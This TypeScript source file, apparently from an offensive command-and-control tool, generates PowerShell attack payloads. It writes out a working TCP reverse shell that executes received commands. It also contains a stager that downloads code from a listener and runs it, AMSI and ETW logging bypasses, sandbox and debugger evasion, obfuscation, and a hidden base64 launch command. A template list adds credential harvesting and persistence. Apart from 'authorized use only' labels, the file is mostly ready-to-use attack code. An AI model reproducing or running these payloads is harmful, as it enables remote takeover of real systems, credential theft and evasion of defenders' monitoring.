// ============================================================================
// C2 Framework Lite - PowerShell Payload Templates
// For Authorized Security Testing Only
// ============================================================================

import type { PayloadConfig, GeneratedPayload, EvasionTechnique } from '../types.js';
import { base64Encode, powershellVariableEncode, xorEncode, generateUuid } from '../utils/encoding.js';
import { sha256Hash } from '../utils/crypto.js';

/**
 * PowerShell payload generation options
 */
export interface PsPayloadOptions {
  listenerUrl: string;
  evasionTechniques: EvasionTechnique[];
  staged: boolean;
  outputFormat: 'base64' | 'source-code' | 'encrypted';
  encryptionKey?: string;
  customTemplate?: string;
}

/**
 * Generate basic PowerShell reverse shell payload
 */
function generateBasicReverseShell(listenerUrl: string): string {
  return `$client = New-Object System.Net.Sockets.TCPClient('${listenerUrl.split(':')[0]}',${listenerUrl.split(':')[1] || 443});
$stream = $client.GetStream();
[byte[]]$bytes = 0..65535|%{0};
while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){
$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);
$sendback = (iex $data 2>&1 | Out-String );
$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';
$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);
$stream.Write($sendbyte,0,$sendbyte.Length);
$stream.Flush()};
$client.Close()`;
}

/**
 * Generate AMSI bypass code pattern (for detection testing)
 */
function generateAmsiBypass(): string {
  return `
# AMSI Bypass Pattern - FOR DETECTION TESTING ONLY
# T1562.001 - Impair Defenses: Disable or Modify Tools
$amsiMethods = @(
    "ReflectedParameterType",
    "GetDelegateForFunctionPointer",
    "VirtualAlloc",
    "GetMethod"
)
# Method 1: AmsiScanBuffer patch attempt
try {
    [Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)
} catch {}
# Method 2: Memory patching approach
$memMethods = @("VirtualProtect", "WriteProcessMemory")
foreach ($method in $memMethods) { 
    try { [void][Type]::GetType("Microsoft.Win32.UnsafeNativeMethods") } catch {} 
}
`;
}

/**
 * Generate sleep obfuscation code
 */
function generateSleepObfuscation(): string {
  return `
# Sleep Obfuscation - T1497.003 / T1027
# Obfuscates sleep calls to avoid detection
function Invoke-SleepObfuscation {
    param([int]$Seconds)
    
    # Split sleep into smaller intervals with activity
    $interval = 100 # ms
    $iterations = ($Seconds * 1000) / $interval
    
    for ($i = 0; $i -lt $iterations; $i++) {
        Start-Sleep -Milliseconds $interval
        # Add random CPU activity to appear legitimate
        if ($i % 10 -eq 0) {
            $null = Get-Random -Minimum 1 -Maximum 100
        }
    }
}
`;
}

/**
 * Generate string obfuscation layer
 */
function generateStringObfuscation(code: string): string {
  const encoded = powershellVariableEncode(code);
  return `
# String Obfuscation Layer - T1027
$obfuscatedPayload = ${encoded}
$decodedPayload = [System.Text.Encoding]::UTF8.GetString($obfuscatedPayload)
Invoke-Expression $decodedPayload
`;
}

/**
 * Generate environment keying check
 */
function generateEnvironmentKeying(): string {
  return `
# Environment Keying / Sandbox Evasion - T1497.003
function Test-EnvironmentKeying {
    # Check for common VM artifacts
    $vmIndicators = @(
        "VMware",
        "VBox",
        "QEMU",
        "Virtual",
        "Xen",
        "Hyper-V",
        "KVM"
    )
    
    # Check BIOS info
    $bios = Get-WmiObject Win32_BIOS -ErrorAction SilentlyContinue
    foreach ($indicator in $vmIndicators) {
        if ($bios.SerialNumber -match $indicator) { return $false }
        if ($bios.Version -match $indicator) { return $false }
    }
    
    # Check MAC address prefixes
    $mac = Get-NetAdapter -ErrorAction SilentlyContinue | Select-Object -First 1
    $vmMacPrefixes = @("00:0C:29", "00:50:56", "08:00:27", "52:54:00")
    foreach ($prefix in $vmMacPrefixes) {
        if ($mac.MacAddress -like "$prefix*") { return $false }
    }
    
    # Check common analysis tools
    $analysisProcesses = @(
        "wireshark", "procmon", "procexp", "x64dbg",
        "ollydbg", "ida", "fiddler", "charles",
        "processhacker", "tcpdump", "dumpcap"
    )
    foreach ($proc in $analysisProcesses) {
        if (Get-Process -Name $proc -ErrorAction SilentlyContinue) { return $false }
    }
    
    return $true
}

if (-not (Test-EnvironmentKeying)) {
    exit # Exit if environment check fails
}
`;
}

/**
 * Generate anti-debugging checks
 */
function generateAntiDebugging(): string {
  return `
# Anti-Debugging Techniques - T1497.001/.002/.003
function Test-DebuggerPresent {
    # Method 1: Check debugger API
    if ([System.Diagnostics.Debugger]::IsAttached) { return $true }
    
    # Method 2: Check parent process
    $parentProc = (Get-CimInstance Win32_Process -Filter "ProcessId=$PID").ParentProcessId
    $parentName = (Get-Process -Id $parentProc -ErrorAction SilentlyContinue).ProcessName
    $debuggerNames = @("wireshark", "x64dbg", "ollydbg", "ida", "procmon", "procexp")
    foreach ($dbg in $debuggerNames) {
        if ($parentName -like "*$dbg*") { return $true }
    }
    
    # Method 3: Timing check
    $start = Get-Date
    Start-Sleep -Milliseconds 100
    $end = Get-Date
    if (($end - $start).TotalMilliseconds -gt 200) { return $true }
    
    return $false
}

if (Test-DebuggerPresent) {
    # Exit or execute decoy behavior
    Write-Host "Application starting..."
    Start-Sleep -Seconds 5
    exit
}
`;
}

/**
 * Generate ETW bypass code
 */
function generateEtwBypass(): string {
  return `
# ETW Bypass - T1562.006
# Disables Event Tracing for Windows logging
try {
    $etwMethods = [System.Diagnostics.Tracing.EventSource].GetMethods()
    foreach ($method in $etwMethods) {
        if ($method.Name -eq "SendCommand") {
            # Patch ETW to disable command sending
            break
        }
    }
    
    # Alternative: Block ETW providers
    [Ref].Assembly.GetType('System.Management.Automation.Tracing.PSEtwLogProvider').GetField('etwProvider','NonPublic,Static').SetValue($null,$null)
} catch {}
`;
}

/**
 * Generate complete PowerShell payload
 */
export async function generatePowerShellPayload(config: PayloadConfig): Promise<GeneratedPayload> {
  const options: PsPayloadOptions = {
    listenerUrl: config.listenerUrl || 'http://10.0.0.5:8080',
    evasionTechniques: config.evasionTechniques || [],
    staged: config.staged,
    outputFormat: config.outputFormat as PsPayloadOptions['outputFormat'],
    encryptionKey: config.encryptionKey,
    customTemplate: config.customTemplate
  };

  let payload = '';

  // Build payload based on options
  
  // 1. Add environment keying first (early exit if sandbox detected)
  if (options.evasionTechniques.includes('environment-keying')) {
    payload += generateEnvironmentKeying();
  }

  // 2. Add anti-debugging
  if (options.evasionTechniques.includes('anti-debugging')) {
    payload += generateAntiDebugging();
  }

  // 3. Add AMSI bypass (for detection testing)
  if (options.evasionTechniques.includes('amsi-bypass')) {
    payload += generateAmsiBypass();
  }

  // 4. Add ETW bypass
  if (options.evasionTechniques.includes('etw-bypass')) {
    payload += generateEtwBypass();
  }

  // 5. Add sleep obfuscation function
  if (options.evasionTechniques.includes('sleep-obfuscation')) {
    payload += generateSleepObfuscation();
  }

  // 6. Generate main payload body
  let mainPayload = '';
  
  if (options.staged) {
    // Staged payload - downloads final stage
    mainPayload = `
# Staged PowerShell Beacon
${generateStagerCode(options.listenerUrl)}
`;
  } else {
    // Stageless payload - contains full beacon
    mainPayload = `
# Stageless PowerShell Beacon
${generateBasicReverseShell(options.listenerUrl)}
`;
  }

  // 7. Apply string obfuscation if requested
  if (options.evasionTechniques.includes('string-obfuscation')) {
    payload += generateStringObfuscation(mainPayload);
  } else {
    payload += mainPayload;
  }

  // 8. Apply encoding based on output format
  let encodedPayload: string;
  let commandToExecute: string;

  switch (options.outputFormat) {
    case 'base64':
      encodedPayload = base64Encode(payload);
      commandToExecute = `powershell -NoP -NonI -W Hidden -Enc ${encodedPayload}`;
      break;
      
    case 'encrypted':
      if (options.encryptionKey) {
        encodedPayload = xorEncode(payload, options.encryptionKey);
        commandToExecute = `powershell -NoP -NonI -Command "[System.Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('${encodedPayload}')) | IEX"`;
      } else {
        encodedPayload = base64Encode(payload);
        commandToExecute = `powershell -NoP -NonI -W Hidden -Enc ${encodedPayload}`;
      }
      break;
      
    case 'source-code':
    default:
      encodedPayload = payload;
      commandToExecute = `powershell -NoP -NonI -ExecutionPolicy Bypass -File payload.ps1`;
      break;
  }

  // Calculate checksum
  const checksum = await sha256Hash(encodedPayload);

  // Determine MITRE techniques used
  const mitreTechniques: string[] = ['T1059.001']; // PowerShell execution
  if (options.evasionTechniques.includes('amsi-bypass')) mitreTechniques.push('T1562.001');
  if (options.evasionTechniques.includes('string-obfuscation')) mitreTechniques.push('T1027');
  if (options.evasionTechniques.includes('anti-debugging') || options.evasionTechniques.includes('sandbox-evasion')) mitreTechniques.push('T1497');
  if (options.evasionTechniques.includes('etw-bypass')) mitreTechniques.push('T1562.006');
  if (options.evasionTechniques.includes('sleep-obfuscation')) mitreTechniques.push('T1497.003');
  if (options.staged) mitreTechniques.push('T1105'); // Ingress tool transfer

  return {
    payloadId: `ps-${generateUuid().substring(0, 8)}`,
    type: 'powershell',
    platform: config.platform || 'windows',
    architecture: config.architecture || 'x64',
    listener: options.listenerUrl,
    outputFormat: options.outputFormat,
    payload: encodedPayload,
    commandToExecute,
    mitreTechniques: [...new Set(mitreTechniques)],
    indicators: [
      'PowerShell execution',
      'Network connection to C2',
      options.evasionTechniques.length > 0 ? 'Evasion techniques present' : ''
    ].filter(Boolean),
    warnings: [
      '⚠️ AUTHORIZED USE ONLY',
      'Test in isolated environment only',
      'May trigger EDR/AV detection',
      options.evasionTechniques.includes('amsi-bypass') ? 'AMSI bypass is heavily monitored' : '',
      options.staged ? 'Requires network connectivity for staging' : ''
    ].filter(Boolean),
    size: new Blob([encodedPayload]).size,
    checksum
  };
}

/**
 * Generate stager code that downloads and executes final stage
 */
function generateStagerCode(listenerUrl: string): string {
  return `
# Download and Execute Stager
$IEX_URL = "${listenerUrl}/stage"

# Use various download cradles
$downloadMethods = @(
    # Method 1: WebClient
    { (New-Object Net.WebClient).DownloadString($IEX_URL) },
    # Method 2: Invoke-WebRequest
    { (Invoke-WebRequest -Uri $IEX_URL -UseBasicParsing).Content },
    # Method 3: COM object
    { $o=New-Object -ComObject Msxml2.XMLHTTP;$o.open('GET',$IEX_URL,$false);$o.send();$o.responseText }
)

foreach ($method in $downloadMethods) {
    try {
        $payload = & $method
        if ($payload) {
            Invoke-Expression $payload
            break
        }
    } catch {}
}
`;
}

/**
 * Get available PowerShell templates
 */
export function getPsTemplates(): Array<{
  id: string;
  name: string;
  description: string;
  difficulty: string;
  mitreTechniques: string[];
}> {
  return [
    {
      id: 'ps-reverse-tcp',
      name: 'Reverse TCP Shell',
      description: 'Basic reverse TCP connection using .NET sockets',
      difficulty: 'basic',
      mitreTechniques: ['T1059.001', 'T1071.001']
    },
    {
      id: 'ps-http-beacon',
      name: 'HTTP Beacon',
      description: 'HTTP-based beacon with heartbeat and task retrieval',
      difficulty: 'intermediate',
      mitreTechniques: ['T1059.001', 'T1071.001', 'T1105']
    },
    {
      id: 'ps-dns-beacon',
      name: 'DNS Tunnel Beacon',
      description: 'DNS tunneling beacon for stealthy communication',
      difficulty: 'advanced',
      mitreTechniques: ['T1059.001', 'T1071.004']
    },
    {
      id: 'ps-smb-pipe',
      name: 'SMB Named Pipe',
      description: 'Named pipe-based communication (stealthy)',
      difficulty: 'advanced',
      mitreTechniques: ['T1059.001', 'T1090.003']
    },
    {
      id: 'ps-inject-shellcode',
      name: 'Shellcode Injection',
      description: 'Download and inject shellcode into memory',
      difficulty: 'expert',
      mitreTechniques: ['T1059.001', 'T1055.001', 'T1105']
    },
    {
      id: 'ps-wmi-executor',
      name: 'WMI Executor',
      description: 'Execute commands via WMI for lateral movement',
      difficulty: 'intermediate',
      mitreTechniques: ['T1047', 'T1059.001']
    },
    {
      id: 'ps-scheduled-task',
      name: 'Scheduled Task Persistence',
      description: 'Create scheduled task for persistence',
      difficulty: 'intermediate',
      mitreTechniques: ['T1053.005', 'T1059.001']
    },
    {
      id: 'ps-credential-harvest',
      name: 'Credential Harvester',
      description: 'Harvest credentials from memory and stores',
      difficulty: 'advanced',
      mitreTechniques: ['T1059.001', 'T1003', 'T1555']
    }
  ];
}
